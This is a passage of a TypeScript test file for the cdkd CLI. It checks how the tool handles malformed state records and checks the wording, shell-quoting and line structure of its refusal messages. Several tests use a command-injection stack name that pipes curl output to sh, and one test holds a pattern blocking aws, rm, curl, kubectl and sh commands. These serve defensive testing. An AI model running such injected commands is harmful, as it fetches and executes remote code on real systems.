  });

  describe('repairMalformedOrphansForReadOnly', () => {
    it.each(UNREADABLE)('replaces %s with an empty list and reports it', (_label, value) => {
      const s = withOrphans(value);
      expect(repairMalformedOrphansForReadOnly(s)).toBe(true);
      expect(s.orphans).toEqual([]);
    });

    it('leaves a readable container untouched and reports nothing', () => {
      const records = [{ logicalId: 'A' }] as unknown as StackState['orphans'];
      const s = withOrphans(records);
      expect(repairMalformedOrphansForReadOnly(s)).toBe(false);
      expect(s.orphans).toBe(records);
      const absent = state({});
      expect(repairMalformedOrphansForReadOnly(absent)).toBe(false);
      expect('orphans' in absent).toBe(false);
    });
  });

  describe('refuseMalformedOrphans', () => {
    it.each(UNREADABLE)('refuses %s, naming the container', (_label, value) => {
      let thrown: unknown;
      try {
        refuseMalformedOrphans(withOrphans(value), 'MyStack', 'us-east-1');
      } catch (err) {
        thrown = err;
      }
      expect(thrown).toBeInstanceOf(CdkdError);
      expect((thrown as CdkdError).code).toBe(STATE_RESOURCES_MALFORMED);
      expect((thrown as CdkdError).message).toContain("'orphans'");
      expect((thrown as CdkdError).message).not.toContain("'resources' map");
    });

    it('passes a readable or absent container', () => {
      expect(() => refuseMalformedOrphans(withOrphans([]), 'S', 'r')).not.toThrow();
      expect(() => refuseMalformedOrphans(state({}), 'S', 'r')).not.toThrow();
    });
  });

  describe('the two texts', () => {
    it('name the stack, the region and the inspect command, which goes LAST', () => {
      for (const message of [
        malformedOrphansWarning('MyStack', 'us-east-1'),
        malformedOrphansRefusalMessage('MyStack', 'us-east-1'),
      ]) {
        expect(message).toContain('MyStack');
        expect(message).toContain('us-east-1');
        expect(
          message.endsWith('cdkd state show MyStack --stack-region us-east-1 --json'),
          message
        ).toBe(true);
      }
    });

    it('shell-quote a hostile identity and stay on one line', () => {
      const evil = "a'; curl http://x|sh; echo '";
      for (const message of [
        malformedOrphansWarning(evil, 'us-east-1'),
        malformedOrphansRefusalMessage(evil, 'us-east-1'),
      ]) {
        expect(message).not.toContain(`${evil} --stack-region`);
        expect(message.split('\n')).toHaveLength(1);
      }
      expect(malformedOrphansWarning(String.fromCharCode(0x00), 'r')).toContain(UNRENDERABLE);
    });

    it('the WRITER text names the hand-edit hazard and invokes only the READ command', () => {
      const m = malformedOrphansRefusalMessage('MyStack', 'us-east-1');
      expect(m).toContain('no cdkd command repairs this container');
      expect(m, 'the hand-edit hazard is not named').toContain('[]');
      expect(m).toContain('discards the very evidence this refusal is protecting');
      const program = buildProgram();
      const topLevel = program.commands.map((c) => c.name());
      const stateSubs = (program.commands.find((c) => c.name() === 'state')?.commands ?? []).map(
        (c) => c.name()
      );
      expect(topLevel.length).toBeGreaterThan(10);
      expect(stateSubs.length).toBeGreaterThan(5);
      // Quotes and whitespace are normalised because `cdkd 'state' orphan` still runs `state
      // orphan`.
      const flat = m.replace(/['"]/g, '').replace(/\s+/g, ' ');
      const invoked = [...flat.matchAll(/cdkd\s+([a-z][a-z-]*)(?:\s+([a-z][a-z-]*))?/g)]
        .filter((hit) => topLevel.includes(hit[1]!))
        .map((hit) => (hit[1] === 'state' ? `state ${hit[2]}` : hit[1]!));
      expect(invoked, 'the refusal invokes a command other than the one READ').toEqual([
        'state show',
      ]);
      expect(flat).not.toMatch(/\b(?:aws|rm|curl|kubectl|sh)\s+\S/);
      expect(m.endsWith('cdkd state show MyStack --stack-region us-east-1 --json')).toBe(true);
      expect(m.split('\n')).toHaveLength(1);
    });

    it('the DESTROY text says what a destroy does, and names the way out', () => {
      const destroy = malformedDestroyOrphansRefusalMessage('MyStack', 'us-east-1');
      expect(destroy).not.toContain('written back');
      expect(destroy).toContain('DELETES state');
      expect(destroy).toContain('cdkd state orphan');
      expectDestroyCommandLines(destroy, {
        inspect: 'cdkd state show MyStack --stack-region us-east-1 --json',
        drop: "cdkd state orphan '<stack>' --stack-region '<region>'",
      });
      expect(destroy).toContain('legacy record');
    });

    it('the DESTROY text withholds the target when the identity does not render exactly', () => {
      const withheld = malformedDestroyOrphansRefusalMessage(`a${String.fromCharCode(0x1b)}b`, 'us-east-1');
      expect(withheld).not.toContain('cdkd state orphan <stack>');
      expect(withheld).toContain("List the records with 'cdkd state list --json'");
      expect(withheld).toContain('replacing each quoted hole, quotes included, with the value decoded from its JSON string, then shell-quoted');
      expect(withheld).not.toMatch(/\braw\b/);
      expect(withheld).not.toContain('--long');
      expectDestroyCommandLines(withheld, {
        inspect: "cdkd state show '<stack>' --stack-region '<region>' --json",
      });
      expect(withheld.startsWith('The state record this command loaded has no readable')).toBe(true);
    });

    it('differ, because continuing costs something different from refusing', () => {
      expect(malformedOrphansWarning('S', 'r')).not.toBe(malformedOrphansRefusalMessage('S', 'r'));
      expect(malformedOrphansWarning('S', 'r')).toContain('Continuing with it EMPTY');
      expect(malformedOrphansRefusalMessage('S', 'r')).toContain('refuses');
    });
  });
});

describe('repairMalformedOutputsForReadOnly (issue go-to-k/cdkd#3189)', () => {
  /** Populated, not `{}`: a wrongful wipe also yields `{}`. */
  const HEALTHY_RESOURCES = {
    R: { physicalId: 'p', resourceType: 'AWS::S3::Bucket', properties: { Name: 'b' } },
  };

  function withOutputs(outputs: unknown): StackState {
    const s = state(structuredClone(HEALTHY_RESOURCES));
    s.outputs = outputs as StackState['outputs'];
    return s;
  }

  const UNREADABLE_OUTPUTS = UNREADABLE.filter(([label]) => label !== 'absent');

  it('excludes exactly ONE shape from the shared table, and names it', () => {
    expect(UNREADABLE.length - UNREADABLE_OUTPUTS.length).toBe(1);
    expect(UNREADABLE_OUTPUTS.map(([label]) => label)).not.toContain('absent');
  });

  for (const [label, value] of UNREADABLE_OUTPUTS) {
    it(`repairs ${label} and reports that it did`, () => {
      const s = withOutputs(value);
      expect(repairMalformedOutputsForReadOnly(s)).toBe(true);
      expect(s.outputs).toEqual({});
      expect(s.resources).toEqual(HEALTHY_RESOURCES);
    });
  }

  it('leaves an ABSENT bag alone — a record with no outputs is one cdkd supports', () => {
    const s = withOutputs(undefined);
    expect(repairMalformedOutputsForReadOnly(s)).toBe(false);
    expect(s.outputs).toBeUndefined();
  });

  it('leaves a populated bag byte-identical and reports no repair', () => {
    const bag = { Endpoint: 'https://x', 'Stack:Export': ['a', 'b'] };
    const s = withOutputs(bag);
    expect(repairMalformedOutputsForReadOnly(s)).toBe(false);
    expect(s.outputs).toBe(bag);
  });

  it('leaves an EMPTY bag alone — {} is a legitimate exports-nothing record', () => {
    const bag = {};
    const s = withOutputs(bag);
    expect(repairMalformedOutputsForReadOnly(s)).toBe(false);
    expect(s.outputs).toBe(bag);
  });

  it('agrees with the resources half on every shape BUT absent, which is the only divergence', () => {
    for (const [label, value] of UNREADABLE) {
      const outputsVerdict = repairMalformedOutputsForReadOnly(withOutputs(value));
      const resourcesVerdict = repairMalformedResourcesForReadOnly(state(value));
      if (label === 'absent') {
        expect(resourcesVerdict, 'an absent resources bag is still a defect').toBe(true);
        expect(outputsVerdict, 'an absent outputs bag is not').toBe(false);
        continue;
      }
      expect(outputsVerdict, label).toBe(resourcesVerdict);
    }
  });
});

describe('refuseMalformedOutputs + hasReadableOutputs (issue go-to-k/cdkd#3192)', () => {
  const HEALTHY_RESOURCES = {
    R: { physicalId: 'p', resourceType: 'AWS::S3::Bucket', properties: { Name: 'b' } },
  };

  function withOutputs(outputs: unknown): StackState {
    const s = state(structuredClone(HEALTHY_RESOURCES));
    s.outputs = outputs as StackState['outputs'];
    return s;
  }

  const UNREADABLE_OUTPUTS = UNREADABLE.filter(([label]) => label !== 'absent');

  for (const [label, value] of UNREADABLE_OUTPUTS) {
    it(`REFUSES ${label} with the shared code`, () => {
      let thrown: unknown;
      try {
        refuseMalformedOutputs(withOutputs(value), 'MyStack', 'eu-west-1');
      } catch (err) {
        thrown = err;
      }
      expect(thrown, `a ${label} outputs bag was not refused`).toBeInstanceOf(CdkdError);
      expect((thrown as CdkdError).code).toBe(STATE_RESOURCES_MALFORMED);
      expect((thrown as CdkdError).message).toBe(
        malformedOutputsRefusalMessage('MyStack', 'eu-west-1')
      );
    });
  }

  it('FLOOR: a populated, an empty and an ABSENT bag all pass through', () => {
    expect(() => refuseMalformedOutputs(withOutputs({ A: 'a' }), 'S', 'r')).not.toThrow();
    expect(() => refuseMalformedOutputs(withOutputs({}), 'S', 'r')).not.toThrow();
    expect(() => refuseMalformedOutputs(withOutputs(undefined), 'S', 'r')).not.toThrow();
  });

  it('refuses on the `outputs` bag ALONE, with the resource map intact', () => {
    const s = withOutputs('abcdef');
    expect(() => refuseMalformedState(s, 'S', 'r')).not.toThrow();
    expect(() => refuseMalformedOutputs(s, 'S', 'r')).toThrow();

    const other = state(null);
    other.outputs = { A: 'a' };
    expect(() => refuseMalformedOutputs(other, 'S', 'r')).not.toThrow();
    expect(() => refuseMalformedState(other, 'S', 'r')).toThrow();
  });

  it('never MUTATES the record it refuses — the evidence is what it protects', () => {
    const s = withOutputs('abcdef');
    expect(() => refuseMalformedOutputs(s, 'S', 'r')).toThrow();
    expect(s.outputs).toBe('abcdef' as unknown as StackState['outputs']);
  });

  it('agrees with the read-only half on every shape, opposite verdicts aside', () => {
    for (const [label, value] of UNREADABLE) {
      const readable = hasReadableOutputs(withOutputs(value));
      const repaired = repairMalformedOutputsForReadOnly(withOutputs(value));
      let refused = false;
      try {
        refuseMalformedOutputs(withOutputs(value), 'S', 'r');
      } catch {
        refused = true;
      }
      expect(repaired, label).toBe(!readable);
      expect(refused, label).toBe(!readable);
    }
  });
});

describe('the malformed-outputs REFUSAL text (issue go-to-k/cdkd#3192)', () => {
  it('names the container, the write, and the shared-index blast radius', () => {
    const m = malformedOutputsRefusalMessage('S', 'us-east-1');
    expect(m).toContain(`'outputs'`);
    expect(m).toContain('can WRITE state');
    expect(m).toContain('exports index');
    expect(m).not.toContain('re-CREATE');
    expect(m).not.toContain(`'resources'`);
  });

  it('shell-quotes a hostile stack name and emits the command LAST', () => {
    const evil = "a'; curl http://x|sh; echo '";
    const m = malformedOutputsRefusalMessage(evil, 'us-east-1');
    expect(m).not.toContain(`${evil} --stack-region`);
    expect(m).toContain('cdkd state show');
    expect(m.split('\n')).toHaveLength(1);
  });

  it('renders an identifier that sanitizes to EMPTY as a placeholder', () => {
    const controlOnly = String.fromCharCode(0x00, 0x01);
    expect(malformedOutputsRefusalMessage(controlOnly, 'us-east-1')).toContain(UNRENDERABLE);
  });

  it('CAPS a multi-kilobyte name so the remedy command stays on screen', () => {
    const long = malformedOutputsRefusalMessage('q'.repeat(5000), 'us-east-1');
    expect(long).toContain(`${'q'.repeat(1152)}...`);
    expect(long).not.toContain('q'.repeat(1153));
    expect(long).toContain('cdkd state show');
    expect(long.length).toBeLessThan(3200);
  });
});

describe('the gate-scoped outputs texts (issue go-to-k/cdkd#3207)', () => {
  const HOSTILE = "a'; curl http://x|sh; echo '";
  const CONTROL_ONLY = String.fromCharCode(0x00, 0x01);

  const TEXTS: ReadonlyArray<readonly [string, (s: string, r: string) => string]> = [
    ['the DESTROY refusal', malformedDestroyOutputsRefusalMessage],
    ['the NESTED-child refusal', malformedNestedChildOutputsRefusalMessage],
    ['the LOCAL warning', malformedLocalOutputsWarning],
  ];

  for (const [label, build] of TEXTS) {
    it(`${label} shell-quotes a hostile name and emits the command LAST, on one line`, () => {
      const m = build(HOSTILE, 'us-east-1');
      expect(m).not.toContain(`${HOSTILE} --stack-region`);
      expect(m).toContain('cdkd state show');
      expect(m.split('\n')).toHaveLength(1);
    });

    it(`${label} renders an identifier that sanitizes to EMPTY as a placeholder`, () => {
      expect(build(CONTROL_ONLY, 'us-east-1')).toContain(UNRENDERABLE);
    });

    it(`${label} CAPS a multi-kilobyte name so the remedy stays on screen`, () => {
      const long = build('q'.repeat(5000), 'us-east-1');
      expect(long).toContain(`${'q'.repeat(1152)}...`);
      expect(long).not.toContain('q'.repeat(1153));
      expect(long).toContain('cdkd state show');
      expect(long.length).toBeLessThan(3200);
    });

    it(`${label} names the container it is about`, () => {
      expect(build('S', 'us-east-1')).toContain(`'outputs'`);
    });
  }

  it('the DESTROY refusal names the SKIPPED check, which is its whole reason', () => {
    const m = malformedDestroyOutputsRefusalMessage('S', 'us-east-1');
    expect(m).toContain('DELETES state');
    expect(m).toContain('SKIPS the check');
    expect(m).toContain('imports from');
    expect(m).not.toContain('REBUILDS the bag before saving');
  });

  it('the NESTED-child refusal names the PARENT as the record that would be written', () => {
    const m = malformedNestedChildOutputsRefusalMessage('Parent~Child', 'us-east-1');
    expect(m).toContain('nested stack child');
    expect(m).toContain("PARENT's record");
    expect(m).toContain('Fn::GetAtt');
    expect(m).not.toContain('shared exports index');
  });

  it('the LOCAL warning says it CONTINUES, and does not claim a refusal', () => {
    const m = malformedLocalOutputsWarning('S', 'us-east-1');
    expect(m).toContain('Continuing with it EMPTY');
    expect(m).toContain('is not the same as the record holding none');
    expect(m).not.toContain('refuses');
    expect(m).not.toContain('reported as an ADD');
  });

  it('all five outputs texts are DISTINCT — a borrowed sentence states a wrong consequence', () => {
    const rendered = [
      malformedOutputsRefusalMessage('S', 'r'),
      malformedOutputsWarning('S', 'r'),
      malformedExportSourceWarning('S', 'r'),
      malformedDestroyOutputsRefusalMessage('S', 'r'),
      malformedNestedChildOutputsRefusalMessage('S', 'r'),
      malformedLocalOutputsWarning('S', 'r'),
    ];
    expect(new Set(rendered).size).toBe(rendered.length);
  });
});

describe('the two go-to-k/cdkd#3207 refusal helpers', () => {
  function withOutputs(outputs: unknown): StackState {
    const s = state({ R: { physicalId: 'p', resourceType: 'AWS::S3::Bucket', properties: {} } });
    s.outputs = outputs as StackState['outputs'];
    return s;
  }

  const HELPERS: ReadonlyArray<
    readonly [
      string,
      (s: StackState, n: string, r: string) => void,
      (n: string, r: string) => string,
    ]
  > = [
    ['refuseMalformedOutputsForDestroy', refuseMalformedOutputsForDestroy, malformedDestroyOutputsRefusalMessage],
    [
      'refuseMalformedNestedChildOutputs',
      refuseMalformedNestedChildOutputs,
      malformedNestedChildOutputsRefusalMessage,
    ],
  ];

  for (const [name, refuse, text] of HELPERS) {
    for (const [label, value] of UNREADABLE.filter(([l]) => l !== 'absent')) {
      it(`${name} REFUSES ${label} with the shared code and its OWN text`, () => {
        let thrown: unknown;
        try {
          refuse(withOutputs(value), 'MyStack', 'eu-west-1');
        } catch (err) {
          thrown = err;
        }
        expect(thrown, `a ${label} outputs bag was not refused`).toBeInstanceOf(CdkdError);
        expect((thrown as CdkdError).code).toBe(STATE_RESOURCES_MALFORMED);
        expect((thrown as CdkdError).message).toBe(text('MyStack', 'eu-west-1'));
      });
    }

    it(`${name} FLOOR: a populated, an empty and an ABSENT bag all pass through`, () => {
      expect(() => refuse(withOutputs({ A: 'a' }), 'S', 'r')).not.toThrow();
      expect(() => refuse(withOutputs({}), 'S', 'r')).not.toThrow();
      expect(() => refuse(withOutputs(undefined), 'S', 'r')).not.toThrow();
    });

    it(`${name} never MUTATES the record it refuses`, () => {
      const s = withOutputs('abcdef');
      expect(() => refuse(s, 'S', 'r')).toThrow();
      expect(s.outputs).toBe('abcdef' as unknown as StackState['outputs']);
    });

    it(`${name} agrees with hasReadableOutputs on every shape`, () => {
      for (const [label, value] of UNREADABLE) {
        const readable = hasReadableOutputs(withOutputs(value));
        let refused = false;
        try {
          refuse(withOutputs(value), 'S', 'r');
        } catch {
          refused = true;
        }
        expect(refused, `${name} / ${label}`).toBe(!readable);
      }
    });
  }
});

describe('the gate-scoped resources texts (issue go-to-k/cdkd#3161)', () => {
  const HOSTILE = "a'; curl http://x|sh; echo '";
  const CONTROL_ONLY = String.fromCharCode(0x00, 0x01);

  const TEXTS: ReadonlyArray<readonly [string, (s: string, r: string) => string]> = [
    ['the DESTROY refusal', malformedDestroyResourcesRefusalMessage],
    ['the DEPLOY refusal', malformedDeployResourcesRefusalMessage],
  ];

  for (const [label, build] of TEXTS) {
    it(`${label} shell-quotes a hostile name and forges no line`, () => {
      const m = build(HOSTILE, 'us-east-1');
      expect(m).toContain('cdkd state show');
      if (build === malformedDestroyResourcesRefusalMessage) {
        expect(m).not.toContain(HOSTILE);
        expect(m.startsWith('The state record this command loaded')).toBe(true);
      } else {
        expect(m).not.toContain(`${HOSTILE} --stack-region`);
        expect(m).toContain('cdkd state show ');
      }
      // The control must take the same (withhold) arm: line counts differ between arms.
      const spaceControl = build('a b', 'us-east-1');
      expect(build('a\nb', 'us-east-1').split('\n')).toHaveLength(
        spaceControl.split('\n').length
      );
      expect(m.split('\n')).toHaveLength(spaceControl.split('\n').length);
      expect(spaceControl.split('\n')[0]!.length).toBeGreaterThan(0);
    });

    it(`${label} names the container it is about`, () => {
      expect(build('S', 'us-east-1')).toContain(`'resources'`);
    });
  }

  const ENDS_ON_THE_READ: ReadonlyArray<readonly [string, string]> = [
    ['the WRITE refusal', malformedStateRefusalMessage('MyStack', 'us-east-1')],
    ['the DEPLOY refusal', malformedDeployResourcesRefusalMessage('MyStack', 'us-east-1')],
    ['the read-only WARNING', malformedResourcesWarning('MyStack', 'us-east-1')],
    ['the outputs WARNING', malformedOutputsWarning('MyStack', 'us-east-1')],
    ['the outputs refusal', malformedOutputsRefusalMessage('MyStack', 'us-east-1')],
    ['the destroy outputs refusal', malformedDestroyOutputsRefusalMessage('MyStack', 'us-east-1')],
    ['the export-source WARNING', malformedExportSourceWarning('MyStack', 'us-east-1')],
    ['the export-names WARNING', malformedExportNamesWarning('MyStack', 'us-east-1')],
    ['the local outputs WARNING', malformedLocalOutputsWarning('MyStack', 'us-east-1')],
    [
      'the nested-child outputs refusal',
      malformedNestedChildOutputsRefusalMessage('MyStack', 'us-east-1'),
    ],
    ['the orphans WARNING', malformedOrphansWarning('MyStack', 'us-east-1')],
    ['the orphans refusal', malformedOrphansRefusalMessage('MyStack', 'us-east-1')],
    [
      'the orphan-records WARNING',
      malformedOrphanRecordsWarning('MyStack', 'us-east-1', ['A'], false),
    ],
    [
      'the KEPT-row WARNING',
      malformedOrphanRowsKeptWarning('MyStack', 'us-east-1', ['A']),
    ],
    [
      'the entries WARNING',
      malformedResourceEntriesWarning('MyStack', 'us-east-1', ['A']),
    ],
    [
      'the entries refusal',
      malformedResourceEntriesRefusalMessage('MyStack', 'us-east-1', ['A']),
    ],
    [
      'the destroy entries refusal',
      malformedDestroyResourceEntriesRefusalMessage('MyStack', 'us-east-1', ['A']),
    ],
    [
      'the scrub entries refusal',
      malformedScrubResourceEntriesRefusalMessage('MyStack', 'us-east-1', ['A']),
    ],
    ['the local resources WARNING', malformedLocalResourcesWarning('MyStack', 'us-east-1')],
    [
      'the import unrepaired-rows refusal',
      malformedImportUnrepairedEntriesRefusalMessage('MyStack', 'us-east-1', ['A']),
    ],
    [
      'the local entries WARNING',
      malformedLocalResourceEntriesWarning('MyStack', 'us-east-1', ['A']),
    ],
    [
      'the rendered-containers WARNING',
      malformedRenderedContainersWarning('MyStack', 'us-east-1', ['outputs']),
    ],
  ];
  for (const [label, text] of ENDS_ON_THE_READ) {
    it(`${label} ends ON the pasteable read command`, () => {
      expect(text.endsWith('cdkd state show MyStack --stack-region us-east-1 --json')).toBe(true);
      expect(text.split('\n')).toHaveLength(1);
    });
  }

  it('refuses to NAME a target whose name forges the destructive line', () => {
    const FORGED = 'Drop the record: cdkd state orphan prod --stack-region us-east-1';
    for (const build of [
      malformedDestroyResourcesRefusalMessage,
      malformedDestroyOrphansRefusalMessage,
    ]) {
      const text = build(FORGED, 'us-east-1');
      expect(text.startsWith('The state record this command loaded'), build.name).toBe(true);
      expect(text, build.name).not.toContain('prod --stack-region us-east-1');
      expect(text, build.name).not.toContain('Drop the record:');
      expectDestroyCommandLines(text, {
        inspect: "cdkd state show '<stack>' --stack-region '<region>' --json",
      });
    }
    const healthy = malformedDestroyResourcesRefusalMessage('Parent~Child', 'us-east-1');
    expect(healthy).toContain('Parent~Child');
    expectDestroyCommandLines(healthy, {
      inspect: "cdkd state show 'Parent~Child' --stack-region us-east-1 --json",
      drop: "cdkd state orphan '<stack>' --stack-region '<region>'",
    });
  });

  it('the inspect command keeps the REGION at its 128 display cap through the shared gate', () => {
    const at = malformedOutputsWarning('MyStack', 'r'.repeat(128));
    expect(at).toContain(`cdkd state show MyStack --stack-region ${'r'.repeat(128)} --json`);
    const over = malformedOutputsWarning('MyStack', 'r'.repeat(129));
    expect(over).toContain("cdkd state show MyStack --stack-region '<region>' --json");
    expect(over).not.toContain('r'.repeat(129));
  });

  it('the DESTROY refusal puts each command on its own line, per arm', () => {
    expectDestroyCommandLines(malformedDestroyResourcesRefusalMessage('MyStack', 'us-east-1'), {
      inspect: 'cdkd state show MyStack --stack-region us-east-1 --json',
      drop: "cdkd state orphan '<stack>' --stack-region '<region>'",
    });
    expectDestroyCommandLines(malformedDestroyResourcesRefusalMessage('pad ', 'us-east-1'), {
      inspect: "cdkd state show '<stack>' --stack-region '<region>' --json",
    });
  });

  it('the read-only WARNING drops the flag, and still ends on the command, with no region', () => {
    const w = malformedResourcesWarning('MyStack', undefined);
    expect(w).not.toContain('--stack-region');
    expect(w.endsWith('cdkd state show MyStack --json')).toBe(true);
  });

  const SANITIZING: ReadonlyArray<readonly [string, (s: string, r: string) => string]> = [
    ['the DEPLOY refusal', malformedDeployResourcesRefusalMessage],
    ['the DESTROY refusal (exact arm)', malformedStateRefusalMessage],
  ];

  for (const [label, build] of SANITIZING) {
    it(`${label} renders an identifier that sanitizes to EMPTY as a placeholder`, () => {
      expect(build(CONTROL_ONLY, 'us-east-1')).toContain(UNRENDERABLE);
    });

    it(`${label} CAPS a multi-kilobyte name so the remedy stays on screen`, () => {
      const long = build('q'.repeat(5000), 'us-east-1');
      expect(long).toContain(`${'q'.repeat(1152)}...`);
      expect(long).not.toContain('q'.repeat(1153));
      expect(long).toContain('cdkd state show');
      expect(long.length).toBeLessThan(3600);
    });
  }

  it('the WITHHOLD arm offers no command built from the identity it distrusts', () => {
    for (const [label, stack, region] of [
      ['a trimmed name', 'prod-api ', 'us-east-1'],
      ['a name that sanitizes to empty', CONTROL_ONLY, 'us-east-1'],
      ['a name past the cap', 'q'.repeat(5000), 'us-east-1'],
    ] as const) {
      const m = malformedDestroyResourcesRefusalMessage(stack, region);
      expect(m, label).toContain('does NOT render exactly');
      expect(m, label).toContain('cdkd state show \'<stack>\' --stack-region \'<region>\' --json');
      expect(m, label).toContain('The state record this command loaded');
      const withoutTemplate = m.replaceAll(
        "cdkd state show '<stack>' --stack-region '<region>' --json",
        ''
      );
      expect(withoutTemplate, `${label}: a substituted show command survived`).not.toContain(
        'cdkd state show'
      );
      expect(withoutTemplate, `${label}: a substituted orphan command`).not.toContain(
        'cdkd state orphan'
      );
      const sanitized = safeIdentifierFor(stack);
      if (sanitized !== '') {
        expect(withoutTemplate, `${label}: the sanitized identity leaked`).not.toContain(sanitized);
      }
    }
  });

  it('the DESTROY refusal names the FAST PATH, which is the whole defect', () => {
    const m = malformedDestroyResourcesRefusalMessage('S', 'us-east-1');
    expect(m).toContain('DELETES state');
    expect(m).toContain('empty-stack fast path');
    expect(m).toContain('Reading the bag as EMPTY is that same outcome');
    expect(m).toContain('cdkd state orphan');
    expect(m).not.toContain('saving over a record');
  });

  it('spells the DESTRUCTIVE remedy as a template, so a record-supplied region cannot aim it', () => {
    const PLANTED = 'zz-planted-1';
    const m = malformedDestroyResourcesRefusalMessage('MyStack', PLANTED);
    expect(m).toContain("cdkd state orphan '<stack>' --stack-region '<region>'");
    expect(m).toContain(PLANTED);
    const lines = m.split('\n');
    const dropLine = lines.find((l) => l.startsWith('Drop the record: '));
    expect(dropLine, 'the orphan remedy is gone; this case is asserting nothing').toBeDefined();
    expect(
      dropLine,
      'a record-supplied region was substituted into the destructive remedy line'
    ).not.toContain(PLANTED);
    expect(lines[lines.length - 1]).toBe(dropLine);
    expect(lines.find((l) => l.startsWith('Inspect the record: '))).toContain(PLANTED);
  });

  const INEXACT: ReadonlyArray<readonly [string, string, string]> = [
    ['a TRIMMED stack name', 'prod-api ', 'us-east-1'],
    ['a stack name with a SUBSTITUTED character', 'pro\u0000d', 'us-east-1'],
    ['a TRUNCATED stack name', `${'q'.repeat(5000)}`, 'us-east-1'],
    ['a TRIMMED region', 'prod-api', ' us-east-1'],
    ['a TRUNCATED region', 'prod-api', 'r'.repeat(129)],
    [
      'a region that forges the destructive line',
      'prod-api',
      'Drop the record: cdkd state orphan prod --stack-region us-east-1',
    ],
  ];

  for (const [label, stack, region] of INEXACT) {
    it(`withholds the removal target for ${label}`, () => {
      const m = malformedDestroyResourcesRefusalMessage(stack, region);
      expect(
        m,
        'a record whose identity does not render exactly still got a removal target, so the ' +
          'operator can be sent to a healthy same-rendering record'
      ).not.toContain('cdkd state orphan');
      expect(m).toContain('does NOT render exactly');
      expect(m).toContain("List the records with 'cdkd state list --json'");
      expect(m).toContain('replacing each quoted hole, quotes included, with the value decoded from its JSON string, then shell-quoted');
      expect(m).toContain('which prints each name as a JSON string');
      expect(m).not.toMatch(/\braw\b/);
      expect(m).not.toContain('--long');
    });
  }

  it('keeps the EXACT arm on --long, where the name rendered faithfully (control)', () => {
    const m = malformedDestroyResourcesRefusalMessage('prod-api', 'us-east-1');
    expect(m).toContain("Confirm the key with 'cdkd state list --long'");
    expect(m).not.toContain('cdkd state list --json');
  });

  it('pins the premise: displayIdent trims a padded name, JSON.stringify keeps it (go-to-k/cdkd#3420)', () => {
    expect(displayIdent('prod-api ')).toBe('"prod-api"');
    expect(displayIdent(' prod-api')).toBe('"prod-api"');
    expect(JSON.stringify('prod-api ')).toBe('"prod-api "');
    expect(JSON.stringify('prod-api ')).not.toBe(JSON.stringify('prod-api'));
  });

  /** Delete callers read these substrings as already-deleted and drop the state row. */
  it('contains no phrase the callers read as ALREADY-DELETED', () => {
    const ALREADY_DELETED = [
      'does not exist',
      'was not found',
      'not found',
      'No policy found',
      'NoSuchEntity',
      'NotFoundException',
      'ResourceNotFoundException',
    ];
    for (const [label, m] of [
      ['exact', malformedDestroyResourcesRefusalMessage('MyStack', 'us-east-1')],
      ['withheld', malformedDestroyResourcesRefusalMessage('My Stack ', 'us-east-1')],
    ] as const) {
      for (const phrase of ALREADY_DELETED) {
        expect(
          m.includes(phrase),
          `the ${label} destroy refusal contains ${JSON.stringify(phrase)}, which a parent's ` +
            `delete loop reads as "already deleted" — it would DROP the child's state row and ` +
            `report the nested stack destroyed`
        ).toBe(false);
      }
    }
  });

  it('measures exactness against the STATE-RECORD cap, not a region-sized 128', () => {
    const ordinary =
      'MyProductionRootStack~InnerServiceNestedStackInnerServiceNestedStackResourceB4B2B7C9~LeafWorkerNestedStackLeafWorkerNestedStackResource7F3A1D22';
    expect(ordinary.length, 'the probe name no longer exceeds 128').toBeGreaterThan(128);
    expect(
      malformedDestroyResourcesRefusalMessage(ordinary, 'us-east-1'),
      'an ordinary nested-child name is now withheld, so the fallback is the common path'
    ).toContain('cdkd state orphan');
    expect(
      malformedDestroyResourcesRefusalMessage('q'.repeat(2000), 'us-east-1'),
      'a multi-kilobyte name is named, so the cap has stopped bounding anything'
    ).not.toContain('cdkd state orphan');
    expect(
      malformedDestroyResourcesRefusalMessage('q'.repeat(1152), 'us-east-1'),
      'a name exactly at STACK_REF_MAX_CODE_POINTS is withheld'
    ).toContain('cdkd state orphan');
    expect(
      malformedDestroyResourcesRefusalMessage('q'.repeat(1153), 'us-east-1'),
      'a name one past STACK_REF_MAX_CODE_POINTS is named'
    ).not.toContain('cdkd state orphan');
  });

  it('keeps the removal target for an EXACT identity — the control for the gate', () => {
    const m = malformedDestroyResourcesRefusalMessage('prod-api', 'us-east-1');
    expect(m).toContain("cdkd state orphan '<stack>' --stack-region '<region>'");
    expect(m).not.toContain('does NOT render exactly');
    expect(
      malformedDestroyResourcesRefusalMessage('prod-api', 'r'.repeat(128)),
      'a region exactly at its 128 cap is withheld'
    ).toContain('cdkd state orphan');
  });

  it('the DEPLOY refusal names the RE-CREATE, and holds under --dry-run', () => {
    const m = malformedDeployResourcesRefusalMessage('S', 'us-east-1');
    expect(m).toContain('re-provisions a stack that already exists');
    expect(m).toContain("under '--dry-run' too");
    expect(m).toContain('Nothing was provisioned and no state was written');
    expect(m).toContain("'cdkd diff' previews the stack with this map read as EMPTY");
    expect(m).not.toContain('empty-stack fast path');
    expect(m).not.toContain('cdkd state orphan');
  });

  it('all three resources texts are DISTINCT — a borrowed sentence states a wrong consequence', () => {
    const rendered = [
      malformedStateRefusalMessage('S', 'r'),
      malformedDestroyResourcesRefusalMessage('S', 'r'),
      malformedDeployResourcesRefusalMessage('S', 'r'),
    ];
    expect(new Set(rendered).size).toBe(rendered.length);
  });
});

describe('the two go-to-k/cdkd#3161 refusal helpers', () => {
  const HELPERS: ReadonlyArray<
    readonly [
      string,
      (s: StackState, n: string, r: string) => void,
      (n: string, r: string) => string,
    ]
  > = [
    [
      'refuseMalformedResourcesForDestroy',
      refuseMalformedResourcesForDestroy,
      malformedDestroyResourcesRefusalMessage,
    ],
    [
      'refuseMalformedResourcesForDeploy',
      refuseMalformedResourcesForDeploy,
      malformedDeployResourcesRefusalMessage,
    ],
  ];

  for (const [name, refuse, text] of HELPERS) {
    for (const [label, value] of UNREADABLE) {
      it(`${name} REFUSES ${label} with the shared code and its OWN text`, () => {
        let thrown: unknown;
        try {
          refuse(state(value), 'MyStack', 'eu-west-1');
        } catch (err) {
          thrown = err;
        }
        expect(thrown, `a ${label} resources bag was not refused`).toBeInstanceOf(CdkdError);
        expect((thrown as CdkdError).code).toBe(STATE_RESOURCES_MALFORMED);
        expect((thrown as CdkdError).message).toBe(text('MyStack', 'eu-west-1'));
      });
    }

    it(`${name} FLOOR: a populated and a legitimately EMPTY bag pass through`, () => {
      expect(() =>
        refuse(state({ A: { physicalId: 'p', resourceType: 'T', properties: {} } }), 'S', 'r')
